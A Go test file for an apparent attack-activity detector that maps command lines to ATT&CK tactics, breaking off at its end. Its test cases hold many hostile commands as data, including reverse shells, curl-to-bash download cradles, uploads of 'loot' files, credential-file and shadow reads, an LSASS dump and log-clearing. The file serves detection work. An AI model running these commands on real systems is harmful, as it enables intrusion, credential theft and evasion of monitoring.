package activity

import (
	"reflect"
	"slices"
	"strings"
	"testing"
	"unicode/utf8"

	"github.com/get-sybers/slopmop/internal/sift"
)

func names(hits []Hit) []string {
	var out []string
	for _, h := range hits {
		out = append(out, h.Name)
	}
	return out
}

func TestRead(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	const ga = "62e90394-69f5-4237-9190-012177145e10"
	tests := []struct {
		name string
		line string
		want []string
	}{
		{"ga by template in the url", "Invoke-RestMethod -Method Post -Uri https://graph.microsoft.com/v1.0/directoryRoles/roleTemplateId=" + ga + "/members/$ref", []string{"GlobalAdministratorAssignment"}},
		{"ga by cmdlet", "New-MgRoleManagementDirectoryRoleAssignment -PrincipalId $sp -RoleDefinitionId " + ga + " -DirectoryScopeId /", []string{"GlobalAdministratorAssignment"}},
		{"ga by name", `Add-MsolRoleMember -RoleName "Company Administrator" -RoleMemberObjectId $id`, []string{"GlobalAdministratorAssignment"}},
		{"ga role only read", "Get-MgRoleManagementDirectoryRoleAssignment -Filter \"roleDefinitionId eq '" + ga + "'\"", nil},
		{"ga template listed in an output", "Global Administrator  " + ga + "  Can manage all aspects", nil},
		{"role member by ref", "curl -X POST https://graph.microsoft.com/v1.0/directoryRoles/9b8c/members/$ref -d @body.json", []string{"RoleAssignment"}},
		{"role assignment rest", `requests.post("https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments", json=body)`, []string{"RoleAssignment"}},
		{"role assignments read", "curl -s https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments", []string{"GraphDirectoryEnumeration"}},
		{"azure rbac", `az role assignment create --assignee $APP --role "User Access Administrator" --scope /`, []string{"RoleAssignment"}},
		{"azure rbac list", "az role assignment list --all", []string{"CloudGroupEnumeration"}},
		{"app role rest", "POST https://graph.microsoft.com/v1.0/servicePrincipals/1f2e/appRoleAssignments", []string{"AppRoleAssignment"}},
		{"app role assigned to", `Invoke-MgGraphRequest -Method POST -Uri "https://graph.microsoft.com/v1.0/servicePrincipals/$id/appRoleAssignedTo" -Body $b`, []string{"AppRoleAssignment"}},
		{"app role cmdlet", "New-MgServicePrincipalAppRoleAssignment -ServicePrincipalId $sp -PrincipalId $sp -ResourceId $graph -AppRoleId $role", []string{"AppRoleAssignment"}},
		{"app role read", "curl -s https://graph.microsoft.com/v1.0/servicePrincipals/1f2e/appRoleAssignments", []string{"GraphDirectoryEnumeration", "CloudServiceDiscovery"}},
		{"consent grant", "az ad app permission admin-consent --id $APP", []string{"AppRoleAssignment"}},
		{"add password rest", "curl -X POST https://graph.microsoft.com/v1.0/applications/77aa/addPassword -d '{}'", []string{"AppCredentialAddition"}},
		{"add password cmdlet", "Add-MgApplicationPassword -ApplicationId $app", []string{"AppCredentialAddition"}},
		{"credential reset", "az ad sp credential reset --id $APP --append", []string{"AppCredentialAddition"}},
		{"token endpoint", "curl -d grant_type=client_credentials https://login.microsoftonline.com/1111/oauth2/v2.0/token", []string{"TokenRequest"}},
		{"cli service principal", "az login --service-principal -u $APP -p $SECRET --tenant $T", []string{"TokenRequest"}},
		{"interactive cli", "az login", nil},
		{"graph sign-in as app", "Connect-MgGraph -TenantId $t -ClientSecretCredential $cred", []string{"TokenRequest"}},
		{"msal", "result = app.acquire_token_for_client(scopes=scope)", []string{"TokenRequest"}},
		{"graph users", "curl -H \"$AUTH\" https://graph.microsoft.com/v1.0/users?$top=999", []string{"GraphDirectoryEnumeration"}},
		{"graph cmdlet", "Get-MgServicePrincipal -All", []string{"GraphDirectoryEnumeration"}},
		{"cli directory", "az ad sp list --all", []string{"GraphDirectoryEnumeration"}},
		{"mailbox rest", "GET https://graph.microsoft.com/v1.0/users/alice@corp.example/messages?$top=50", []string{"MailboxAccess"}},
		{"mailbox cmdlet", "Get-MgUserMessage -UserId $u -All", []string{"MailboxAccess"}},
		{"ews", "https://outlook.office365.com/EWS/Exchange.asmx", []string{"MailboxAccess"}},
		{"teams folder", "https://graph.microsoft.com/v1.0/users/bob/mailFolders/TeamsMessagesData/messages", []string{"TeamsMessageAccess"}},
		{"teams chats", "https://graph.microsoft.com/v1.0/users/bob/chats/getAllMessages", []string{"TeamsMessageAccess"}},
		{"teams channel", "https://graph.microsoft.com/beta/teams/7a/channels/19:abc/messages", []string{"TeamsMessageAccess"}},
		{"sharepoint sites", "https://graph.microsoft.com/v1.0/sites?search=*", []string{"SharePointEnumeration"}},
		{"onedrive", "https://graph.microsoft.com/v1.0/users/bob/drive/root/children", []string{"SharePointEnumeration"}},
		{"sharepoint rest", "https://corp.sharepoint.com/sites/hr/_api/web/lists", []string{"SharePointEnumeration"}},
		{"sharepoint cmdlet", "Get-MgSite -Search '*'", []string{"SharePointEnumeration"}},
		{"secret rest", "curl https://corpvault.vault.azure.net/secrets?api-version=7.4", []string{"KeyVaultSecretRead"}},
		{"secret cli", "az keyvault secret show --vault-name corpvault --name db", []string{"KeyVaultSecretRead"}},
		{"secret cmdlet", "Get-AzKeyVaultSecret -VaultName corpvault", []string{"KeyVaultSecretRead"}},
		{"secret sdk", "value = client.get_secret(name).value", []string{"KeyVaultSecretRead"}},
		{"secret set", "az keyvault secret set --vault-name corpvault --name db --value x", nil},
		{"key list", "curl https://corpvault.vault.azure.net/keys?api-version=7.4", []string{"KeyVaultKeyEnumeration"}},
		{"key unwrap", "POST https://corpvault.vault.azure.net/keys/kek/0a1b/unwrapkey?api-version=7.4", []string{"KeyVaultKeyUnwrap"}},
		{"key unwrap cmdlet", "Invoke-AzKeyVaultKeyOperation -Operation UnwrapKey -VaultName corpvault -Name kek", []string{"KeyVaultKeyUnwrap"}},
		{"vault list", "az keyvault list --query [].name -o tsv", []string{"AzureResourceEnumeration"}},
		{"arm subscriptions", "curl https://management.azure.com/subscriptions?api-version=2022-12-01", []string{"AzureResourceEnumeration"}},
		{"arm write", "curl -X PUT https://management.azure.com/subscriptions/1/resourceGroups/rg?api-version=2022-12-01", nil},
		{"lookalike host", "https://graph.microsoft.com.evil.example/v1.0/users", nil},
		{"unrelated", "nmap -sn 10.20.1.0/24", nil},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := names(table.Read(tt.line)); !slices.Equal(got, tt.want) {
				t.Errorf("Read(%q) = %q, want %q", tt.line, got, tt.want)
			}
		})
	}
}

func TestReadWindows(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	tests := []struct {
		name string
		line string
		want []string
	}{
		{"certutil fetches", `certutil.exe -urlcache -split -f http://198.51.100.7/a.b64 a.b64`, []string{"FileDownload"}},
		{"certutil hashes", `certutil -hashfile a.bin SHA256`, nil},
		{"certutil exports a key", `certutil -exportPFX -p x My 01 ca.pfx`, []string{"CertificateExport"}},
		{"bits job", `bitsadmin /transfer j /download http://198.51.100.7/b C:\b`, []string{"FileDownload"}},
		{"web client to a file", `(New-Object Net.WebClient).DownloadFile($u, $f)`, []string{"FileDownload"}},
		{"cradle", `IEX (New-Object Net.WebClient).DownloadString($u)`, []string{"FileDownload", "DownloadAndExecute"}},
		{"piped cradle", `irm $u | iex`, []string{"DownloadAndExecute"}},
		{"a plain request", `Invoke-WebRequest $u`, nil},
		{"curl to a file", `curl -s -o /tmp/a.bin http://198.51.100.7/a.bin`, []string{"FileDownload"}},
		{"curl calling an api", `curl -s -H "Authorization: Bearer $T" https://api.example.com/v1/items`, nil},
		{"curl sending a file", `curl -s -X POST --data-binary @loot.zip http://198.51.100.7/up`, []string{"FileUpload"}},
		{"curl piped to a shell", `curl -s http://198.51.100.7/a.sh | bash`, []string{"ShellDownloadAndExecute"}},
		{"wget", `wget http://198.51.100.7/a.bin`, []string{"FileDownload"}},
		{"wget posting a file", `wget --post-file=loot.zip http://198.51.100.7/up`, []string{"FileUpload"}},
		{"requests with a file", `requests.post(url, files={"f": open("loot.zip", "rb")})`, []string{"FileUpload"}},
		{"assembly from bytes", `$asm = [System.Reflection.Assembly]::Load($bytes)`, []string{"ReflectiveCodeLoading"}},
		{"assembly in c#", `Assembly.Load(b).EntryPoint.Invoke(null, null);`, []string{"ReflectiveCodeLoading"}},
		{"p/invoke", `[DllImport("kernel32.dll")] public static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p);`, []string{"NativeApiCall"}},
		{"compile at run time", `Add-Type -TypeDefinition $src`, []string{"RuntimeCompilation"}},
		{"load a framework type", `Add-Type -AssemblyName System.Web`, nil},
		{"process start", `[System.Diagnostics.Process]::Start("cmd.exe", "/c whoami")`, []string{"ProcessStart"}},
		{"socket", `$tcp = New-Object System.Net.Sockets.TcpClient("198.51.100.9", 443)`, []string{"NetworkSocket"}},
		{"scriptlet", `regsvr32 /s /n /u /i:http://198.51.100.7/x.sct scrobj.dll`, []string{"SignedBinaryProxyExecution"}},
		{"registering a library", `regsvr32 /s C:\Windows\System32\vbscript.dll`, nil},
		{"dll export", `rundll32.exe C:\Users\Public\a.dll,Start`, []string{"SignedBinaryProxyExecution"}},
		{"inline task", `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe C:\Users\Public\b.xml`, []string{"SignedBinaryProxyExecution"}},
		{"run key by reg", `reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v U /d x /f`, []string{"RunKeyPersistence"}},
		{"run key read", `reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, []string{"RegistryQuery", "BackupSoftwareDiscovery"}},
		{"bits upload", `bitsadmin /transfer j /upload http://198.51.100.7/in C:\loot.zip`, []string{"FileUpload"}},
		{"web client upload", `$wc.UploadFile($u, "C:\loot.zip")`, []string{"FileUpload"}},
		{"run key by .net", `[Microsoft.Win32.Registry]::CurrentUser.OpenSubKey("Software\Microsoft\Windows\CurrentVersion\Run", $true).SetValue("U", "x")`, []string{"RunKeyPersistence"}},
		{"task created", `schtasks.exe /create /tn U /tr x /sc onlogon`, []string{"ScheduledTaskCreation"}},
		{"tasks listed", `schtasks /query /fo list`, nil},
		{"service created", `sc.exe \\dc01 create U binPath= x`, []string{"ServiceCreation"}},
		{"services listed", `sc query`, []string{"ServiceDiscovery", "SecuritySoftwareDiscovery", "BackupSoftwareDiscovery"}},
		{"log cleared", `wevtutil cl Security`, []string{"EventLogClearing"}},
		{"log read", `wevtutil qe Security /c:5`, []string{"LogEnumeration"}},
		{"hive saved", `reg save HKLM\SAM C:\Users\Public\s.hiv`, []string{"RegistryHiveDump"}},
		{"memory dump", `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\l.dmp full`, []string{"SignedBinaryProxyExecution", "LsassDump"}},
		{"scan interface", `[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')`, []string{"AmsiBypass"}},
		{"ldap search", `$s = New-Object System.DirectoryServices.DirectorySearcher([adsi]"")`, []string{"DirectorySearch", "AccountEnumeration"}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := names(table.Read(tt.line)); !slices.Equal(got, tt.want) {
				t.Errorf("Read(%q) = %q, want %q", tt.line, got, tt.want)
			}
		})
	}
}

// linuxCases are short fragments, with variables where a value would go.
// They also feed the corpus that checks every pattern's literals.
//
//nolint:gochecknoglobals // a table shared by two tests
var linuxCases = []struct {
	line string
	want []string
}{
	{`(crontab -l; echo "$JOB") | crontab -`, []string{"ScheduledJobCreation"}},
	{`crontab jobs.txt`, []string{"ScheduledJobCreation"}},
	{`crontab -l`, nil},
	{`crontab -u svc -e`, []string{"ScheduledJobCreation"}},
	{`echo "$JOB" >> /etc/cron.d/sync`, []string{"ScheduledJobCreation"}},
	{`echo "$F" | at now + 1 minute`, []string{"ScheduledJobCreation"}},
	{`systemd-run --on-calendar=hourly "$F"`, []string{"ScheduledJobCreation"}},
	{`systemctl enable --now sync.timer`, []string{"ScheduledJobCreation"}},
	{`cp sync.service /etc/systemd/system/sync.service`, []string{"SystemdUnitCreation"}},
	{`systemctl enable --now sync.service`, []string{"SystemdUnitCreation"}},
	{`systemctl status sshd`, []string{"ServiceDiscovery", "SecuritySoftwareDiscovery"}},
	{`service --status-all`, []string{"ServiceDiscovery"}},
	{`systemctl restart sshd`, nil},
	{`useradd -m -s /bin/bash svc`, []string{"AccountCreation"}},
	{`net user svc "$P" /add`, []string{"AccountCreation"}},
	{`New-LocalUser -Name svc`, []string{"AccountCreation"}},
	{`net user`, []string{"LoggedOnUserDiscovery", "LocalAccountEnumeration"}},
	{`echo "$KEY" >> ~/.ssh/authorized_keys`, []string{"SshKeyPersistence"}},
	{`ssh-copy-id -i k.pub user@10.0.0.5`, []string{"SshKeyPersistence"}},
	{`cat ~/.ssh/authorized_keys`, nil},
	{`echo "$LINE" >> ~/.bashrc`, []string{"ShellProfilePersistence"}},
	{`echo "$LINE" >> ~/.profile`, []string{"ShellProfilePersistence"}},
	{`source ~/.bashrc`, nil},

	{`echo "$RULE" >> /etc/sudoers.d/svc`, []string{"SudoersModification"}},
	{`echo 'svc ALL=(ALL) NOPASSWD: ALL' | tee rule`, []string{"SudoersModification"}},
	{`cat /etc/sudoers`, nil},
	{`chmod u+s "$F"`, []string{"SetuidBit"}},
	{`chmod 4755 /tmp/tool`, []string{"SetuidBit"}},
	{`chmod 755 run.sh`, nil},
	{`docker run --privileged -it alpine sh`, []string{"ContainerEscape"}},
	{`docker run -v /:/host alpine ls /host`, []string{"ContainerEscape"}},
	{`nsenter -t 1 -m -u -i -n sh`, []string{"ContainerEscape"}},
	{`curl --unix-socket /var/run/docker.sock http://localhost/containers/json`, []string{"ContainerEscape", "ContainerResourceDiscovery"}},
	{`docker ps`, []string{"ContainerResourceDiscovery"}},
	{`insmod ./mod.ko`, []string{"KernelModuleLoad"}},
	{`modprobe mod`, []string{"KernelModuleLoad"}},
	{`modprobe -r mod`, nil},
	{`LD_PRELOAD=/tmp/x.so id`, []string{"DynamicLinkerHijack"}},
	{`echo /tmp/x.so > /etc/ld.so.preload`, []string{"DynamicLinkerHijack"}},
	{`find / -perm -4000 -type f 2>/dev/null`, []string{"SetuidFileSearch"}},
	{`find / -perm -u=s -type f`, []string{"SetuidFileSearch"}},
	{`find / -name '*.conf'`, nil},

	{`cat /etc/shadow > s.txt`, []string{"ShadowFileRead"}},
	{`unshadow p s > u`, []string{"ShadowFileRead"}},
	{`cat /etc/passwd`, []string{"LoggedOnUserDiscovery", "AccountEnumeration", "LocalAccountEnumeration"}},
	{`cat ~/.ssh/id_rsa`, []string{"PrivateKeyRead"}},
	{`cp /etc/ssh/ssh_host_rsa_key .`, []string{"PrivateKeyRead"}},
	{`cat ~/.ssh/id_rsa.pub`, nil},
	{`cat ~/.aws/credentials`, []string{"CredentialFileRead"}},
	{`cat ~/.config/gcloud/credentials.db`, []string{"CredentialFileRead"}},
	{`cat ~/.azure/accessTokens.json`, []string{"CredentialFileRead"}},
	{`cp ~/.kube/config .`, []string{"CredentialFileRead"}},
	{`cat ~/.docker/config.json`, []string{"CredentialFileRead"}},
	{`cat ~/.netrc`, []string{"CredentialFileRead"}},
	{`grep -i token ~/.bash_history`, []string{"ShellHistoryRead"}},
	{`curl -s http://169.254.169.254/latest/meta-data/`, []string{"CloudMetadataAccess"}},
	{`curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/`, []string{"CloudMetadataAccess"}}, //nolint:misspell // the header is spelled so
	{`gcore -o dump "$PID"`, []string{"ProcessMemoryDump"}},
	{`cat /proc/$PID/maps`, []string{"ProcessMemoryDump"}},
	{`kubectl get secrets -A -o yaml`, []string{"ClusterSecretRead"}},
	{`cat /var/run/secrets/kubernetes.io/serviceaccount/token`, []string{"ClusterSecretRead"}},
	{`curl -sk "$API/api/v1/namespaces/default/secrets"`, []string{"ClusterSecretRead"}},
	{`kubectl get pods`, []string{"ContainerResourceDiscovery"}},

	{`rm -f /var/log/auth.log`, []string{"LogDeletion"}},
	{`: > /var/log/wtmp`, []string{"LogDeletion"}},
	{`journalctl --vacuum-time=1s`, []string{"LogDeletion"}},
	{`tail /var/log/syslog`, []string{"LogEnumeration"}},
	{`history -c`, []string{"HistoryClearing"}},
	{`rm -f ~/.bash_history`, []string{"HistoryClearing"}},
	{`cat /dev/null > ~/.bash_history`, []string{"HistoryClearing"}},
	{`ln -sf /dev/null ~/.bash_history`, []string{"HistoryClearing"}},
	{`unset HISTFILE`, []string{"HistoryDisabling"}},
	{`export HISTFILE=/dev/null`, []string{"HistoryDisabling"}},
	{`export HISTSIZE=0`, []string{"HistoryDisabling"}},
	{`set +o history`, []string{"HistoryDisabling"}},
	{`export SSL_CERT_FILE=/etc/ssl/certs/ca-certificates.crt`, nil},
	{`export HTTP_PROXY=http://proxy.corp.example.com:3128`, nil},
	{`setenforce 0`, []string{"SecurityToolDisabling"}},
	{`systemctl stop auditd`, []string{"SecurityToolDisabling"}},
	{`service rsyslog stop`, []string{"SecurityToolDisabling"}},
	{`auditctl -e 0`, []string{"SecurityToolDisabling"}},
	{`pkill -9 auditd`, []string{"SecurityToolDisabling"}},
	{`systemctl status auditd`, []string{"ServiceDiscovery", "SecuritySoftwareDiscovery"}},
	{`iptables -F`, []string{"FirewallDisabling"}},
	{`iptables -P INPUT ACCEPT`, []string{"FirewallDisabling"}},
	{`ufw disable`, []string{"FirewallDisabling"}},
	{`nft flush ruleset`, []string{"FirewallDisabling"}},
	{`systemctl disable --now firewalld`, []string{"FirewallDisabling"}},
	{`Set-NetFirewallProfile -All -Enabled False`, []string{"FirewallDisabling"}},
	{`netsh advfirewall set allprofiles state off`, []string{"FirewallDisabling"}},
	{`iptables -L -n`, nil},
	{`touch -r /bin/ls "$F"`, []string{"Timestomp"}},
	{`touch --date="2020-01-01" "$F"`, []string{"Timestomp"}},
	{`touch new.txt`, nil},

	{`exec 3<>/dev/tcp/$H/$PORT`, []string{"ReverseShell"}},
	{`ncat "$H" "$PORT" -e "$SH"`, []string{"ReverseShell"}},
	{`nc "$H" "$PORT" -e /bin/sh`, []string{"ReverseShell"}},
	{`socat tcp:$H:$PORT exec:$SH`, []string{"ReverseShell"}},
	{`pty.spawn(shell)`, []string{"ReverseShell"}},
	{`nc -zv 10.0.0.5 22`, []string{"NetworkServiceDiscovery"}},
	{`curl -fsSL "$U" | sudo bash`, []string{"ShellDownloadAndExecute"}},
	{`wget -qO- "$U" | python3`, []string{"ShellDownloadAndExecute"}},
	{`bash -c "$(curl -fsSL "$U")"`, []string{"ShellDownloadAndExecute"}},
	{`bash <(curl -s "$U")`, []string{"ShellDownloadAndExecute"}},
	{`source <(curl -s "$U")`, []string{"ShellDownloadAndExecute"}},
	{`eval "$(wget -qO- "$U")"`, []string{"ShellDownloadAndExecute"}},
	{`curl -s "$U" | jq .`, nil},
	{`tar czf out.tgz dir/`, []string{"ArchiveCreation"}},
	{`zip -r out.zip dir`, []string{"ArchiveCreation"}},
	{`7z a out.7z dir`, []string{"ArchiveCreation"}},
	{`Compress-Archive -Path d -DestinationPath o.zip`, []string{"ArchiveCreation"}},
	{`tar --create --file out.tar dir`, []string{"ArchiveCreation"}},
	{`tar -z -c -f out.tar.gz dir`, []string{"ArchiveCreation"}},
	{`zip -r out dir`, []string{"ArchiveCreation"}},
	{`"C:\Program Files\7-Zip\7z.exe" a -pX out.7z dir`, []string{"ArchiveCreation"}},
	{`7za a -tzip out.zip dir`, []string{"ArchiveCreation"}},
	{`rar a out.rar dir`, []string{"ArchiveCreation"}},
	{`gzip -9 dump.sql`, []string{"ArchiveCreation"}},
	{`mysqldump db | gzip > dump.sql.gz`, []string{"ArchiveCreation"}},
	{`pg_dump db | xz -9 > dump.sql.xz`, []string{"ArchiveCreation"}},
	{`makecab loot.txt loot.cab`, []string{"ArchiveCreation"}},
	{`Compress-7Zip -Path d -ArchiveFileName o.7z`, []string{"ArchiveCreation"}},
	{`[IO.Compression.ZipFile]::CreateFromDirectory($src, $dst)`, []string{"ArchiveCreation"}},
	{`shutil.make_archive("out", "zip", "dir")`, []string{"ArchiveCreation"}},
	{`zipfile.ZipFile("out.zip", "w")`, []string{"ArchiveCreation"}},
	{`tarfile.open("out.tar.gz", "w:gz")`, []string{"ArchiveCreation"}},
	{`tar cf - /srv | ssh ops@10.0.0.5 'cat > srv.tar'`, []string{"ArchiveCreation"}},
	{`find /srv -name '*.bak' -exec gzip {} \;`, []string{"ArchiveCreation"}},
	{`tar xzf out.tgz`, nil},
	{`# the tar command packs the folder`, nil},
	{`# compress with gzip before encoding`, nil},
	{`# WinRAR a popular archiver`, nil},
	{`gzip -d dump.sql.gz`, nil},
	{`gzip -dc dump.sql.gz | head`, nil},
	{`7z x out.7z`, nil},
	{`unzip out.zip`, nil},
}

func TestReadLinux(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	for _, tt := range linuxCases {
		t.Run(tt.line, func(t *testing.T) {
			if got := names(table.Read(tt.line)); !slices.Equal(got, tt.want) {
				t.Errorf("Read(%q) = %q, want %q", tt.line, got, tt.want)
			}
		})
	}
}

func TestReadCountsLinesOnce(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	text := strings.Join([]string{
		"az keyvault secret show --vault-name a --name x",
		"curl https://a.vault.azure.net/secrets/x && az keyvault secret show --vault-name a --name x",
		"echo done",
		"Get-AzKeyVaultSecret -VaultName b",
	}, "\r\n")
	hits := table.Read(text)
	if len(hits) != 1 || hits[0].Name != "KeyVaultSecretRead" || hits[0].Lines != 3 || hits[0].LastLine != 4 {
		t.Errorf("hits = %+v, want KeyVaultSecretRead on 3 lines, the last of them line 4", hits)
	}
	if !slices.Equal(hits[0].Tactics, []string{"CredentialAccess"}) {
		t.Errorf("tactics = %q, want CredentialAccess", hits[0].Tactics)
	}
}

func TestReadKeepsTableOrder(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	text := "az keyvault list\nAdd-MgApplicationPassword -ApplicationId $a\n"
	if got, want := names(table.Read(text)), []string{"AppCredentialAddition", "AzureResourceEnumeration"}; !slices.Equal(got, want) {
		t.Errorf("Read = %q, want %q", got, want)
	}
	hits := table.Read(text)
	if !slices.Equal(hits[0].Attack, []string{"T1098.001"}) || !slices.Equal(hits[1].Attack, []string{"T1580", "T1526"}) {
		t.Errorf("techniques = %q and %q, want those of the data file", hits[0].Attack, hits[1].Attack)
	}
	visited := 0
	table.Each(func(name string, tactics, attack []string) {
		visited++
		if name == "" || len(tactics) == 0 || len(attack) == 0 {
			t.Errorf("Each gave %q with tactics %q and techniques %q", name, tactics, attack)
		}
	})
	if visited != len(table.Names()) {
		t.Errorf("Each visited %d activities of %d", visited, len(table.Names()))
	}
	if got := table.Read(""); got != nil {
		t.Errorf("Read of nothing = %+v, want none", got)
	}
}

func TestTactics(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	got := table.Tactics()
	for _, want := range []string{"PrivilegeEscalation", "InitialAccess", "Collection", "CredentialAccess"} {
		if !slices.Contains(got, want) {
			t.Errorf("Tactics() = %q, lacks %s", got, want)
		}
	}
	sorted := slices.Clone(got)
	slices.Sort(sorted)
	if len(slices.Compact(sorted)) != len(got) {
		t.Errorf("Tactics() = %q, has a duplicate", got)
	}
}

func TestReadInContext(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	const ga = "62e90394-69f5-4237-9190-012177145e10"
	tests := []struct {
		name string
		text string
		want []string
	}{
		{
			"powershell escapes the dollar of $ref",
			"Invoke-RestMethod -Method Post -Uri \"https://graph.microsoft.com/v1.0/directoryRoles/roleTemplateId=" + ga + "/members/`$ref\"",
			[]string{"GlobalAdministratorAssignment"},
		},
		{
			"an address built by concatenation",
			`requests.get("https://graph.microsoft.com/v1.0/users/" + user + "/messages?$top=500")`,
			[]string{"MailboxAccess"},
		},
		{
			"the host held in a variable",
			"GRAPH = \"https://graph.microsoft.com/v1.0\"\nr = requests.get(f\"{GRAPH}/users/{uid}/mailFolders\")\ns = requests.get(GRAPH + \"/sites?search=*\")\nu = requests.get(f\"{GRAPH}/users\")\n",
			[]string{"GraphDirectoryEnumeration", "MailboxAccess", "SharePointEnumeration"},
		},
		{
			"the same paths without the host anywhere",
			"r = requests.get(f\"{BASE}/users/{uid}/mailFolders\")\ns = requests.get(BASE + \"/sites?search=*\")\n",
			nil,
		},
		{
			"a file path is not a graph path",
			"GRAPH=https://graph.microsoft.com/v1.0\ncp /Users/bob/notes.txt C:/Users/bob/out\n",
			nil,
		},
		{
			"a curl command continued over lines",
			"curl -s -X POST \\\n  -H \"Authorization: Bearer $T\" \\\n  https://graph.microsoft.com/v1.0/servicePrincipals/$SP/appRoleAssignments\n",
			[]string{"AppRoleAssignment"},
		},
		{
			"a powershell command continued over lines",
			"Invoke-RestMethod -Method Post `\r\n  -Uri \"$graph/applications/$app/addPassword\"\r\n",
			[]string{"AppCredentialAddition"},
		},
		{
			"the vault held in a variable",
			"VAULT=https://corpvault.vault.azure.net\ncurl \"$VAULT/secrets?api-version=7.4\"\ncurl \"$VAULT/keys?api-version=7.4\"\n",
			[]string{"KeyVaultSecretRead", "KeyVaultKeyEnumeration"},
		},
		{
			"a local secrets folder beside a vault",
			"VAULT=https://corpvault.vault.azure.net\ncat /run/secrets/db ~/.ssh/keys\n",
			nil,
		},
		{
			"the token endpoint with the tenant in a variable",
			"curl -d grant_type=client_credentials \"https://login.microsoftonline.com/$TENANT/oauth2/v2.0/token\"",
			[]string{"TokenRequest"},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := names(table.Read(tt.text)); !slices.Equal(got, tt.want) {
				t.Errorf("Read(%q) = %q, want %q", tt.text, got, tt.want)
			}
		})
	}
}

func TestDecodeRejects(t *testing.T) {
	one := func(fields string) string {
		return `{"contexts":{"c":"x"},"activities":[{"name":"A","tactics":["T"],"attack":["X"],` + fields + `}]}`
	}
	if _, err := decode([]byte(one(`"patterns":["a"]`))); err != nil {
		t.Fatalf("the smallest valid table: %v", err)
	}
	if _, err := decode([]byte(one(`"context":"c","paths":["a"]`))); err != nil {
		t.Fatalf("a table of paths only: %v", err)
	}
	if _, err := decode([]byte(one(`"file":"tab$","paths":["a"]`))); err != nil {
		t.Fatalf("a table of paths in a named file: %v", err)
	}
	if _, err := decode([]byte(one(`"patterns":["a"],"spread":{"least":2,"patterns":["(?P<to>abc)(?P<at>d)"]}`))); err != nil {
		t.Fatalf("a table with a spread: %v", err)
	}
	if _, err := decode([]byte(one(`"patterns":["a"],"spread":{"least":2,"patterns":["(?P<in>x)(?P<to>abc)(?P<at>d)"]}`))); err != nil {
		t.Fatalf("a table with a spread in a window: %v", err)
	}
	tests := map[string]string{
		"not json":                        `{`,
		"no activities":                   `{"contexts":{},"activities":[]}`,
		"trailing data":                   one(`"patterns":["a"]`) + ` x`,
		"unknown field":                   one(`"patterns":["a"],"extra":1`),
		"empty name":                      `{"activities":[{"name":"","tactics":["T"],"attack":["X"],"patterns":["a"]}]}`,
		"named twice":                     `{"activities":[{"name":"A","tactics":["T"],"attack":["X"],"patterns":["a"]},{"name":"A","tactics":["T"],"attack":["X"],"patterns":["b"]}]}`,
		"no tactics":                      `{"activities":[{"name":"A","tactics":[],"patterns":["a"]}]}`,
		"no technique":                    `{"activities":[{"name":"A","tactics":["T"],"patterns":["a"]}]}`,
		"no patterns":                     one(`"patterns":[]`),
		"bad pattern":                     one(`"patterns":["("]`),
		"bad path":                        one(`"context":"c","paths":["("]`),
		"bad unless":                      one(`"patterns":["a"],"unless":"("`),
		"bad context":                     `{"contexts":{"c":"("},"activities":[{"name":"A","tactics":["T"],"attack":["X"],"patterns":["a"]}]}`,
		"paths, no context":               one(`"paths":["a"]`),
		"a file that does not compile":    one(`"file":"(","paths":["a"]`),
		"a file, no paths":                one(`"patterns":["a"],"file":"tab$"`),
		"a file and a context":            one(`"context":"c","file":"tab$","paths":["a"]`),
		"context, no paths":               one(`"patterns":["a"],"context":"c"`),
		"an unknown context":              one(`"context":"d","paths":["a"]`),
		"a spread without a pattern":      one(`"patterns":["a"],"spread":{"least":10,"patterns":[]}`),
		"a spread of one":                 one(`"patterns":["a"],"spread":{"least":1,"patterns":["(?P<to>a)(?P<at>b)"]}`),
		"a spread without its groups":     one(`"patterns":["a"],"spread":{"least":10,"patterns":["(a)(b)"]}`),
		"a spread with a third group":     one(`"patterns":["a"],"spread":{"least":10,"patterns":["(?P<to>a)(?P<at>b)(c)"]}`),
		"a spread that does not compile":  one(`"patterns":["a"],"spread":{"least":10,"patterns":["("]}`),
		"a spread with a window alone":    one(`"patterns":["a"],"spread":{"least":10,"patterns":["(?P<to>a)(?P<in>b)"]}`),
		"a spread with two windows":       one(`"patterns":["a"],"spread":{"least":10,"patterns":["(?P<to>a)(?P<at>b)(?P<in>c)(?P<in>d)"]}`),
		"a spread with a fourth group":    one(`"patterns":["a"],"spread":{"least":10,"patterns":["(?P<to>a)(?P<at>b)(?P<in>c)(d)"]}`),
		"a subject without a label":       one(`"patterns":["a"],"subjects":[{"pattern":"(a)"}]`),
		"a subject without a group":       one(`"patterns":["a"],"subjects":[{"label":"l","pattern":"a"}]`),
		"a subject with two groups":       one(`"patterns":["a"],"subjects":[{"label":"l","pattern":"(a)(b)"}]`),
		"a subject that does not compile": one(`"patterns":["a"],"subjects":[{"label":"l","pattern":"("}]`),
		"a literal with a line break":     one(`"patterns":["first\\nsecond"]`),
	}
	for name, data := range tests {
		t.Run(name, func(t *testing.T) {
			if _, err := decode([]byte(data)); err == nil {
				t.Errorf("decode(%s) gave no error", data)
			}
		})
	}
}

// corpus holds a line for every pattern of the table: what the checks of the
// literals read.
func corpus() []string {
	lines := []string{
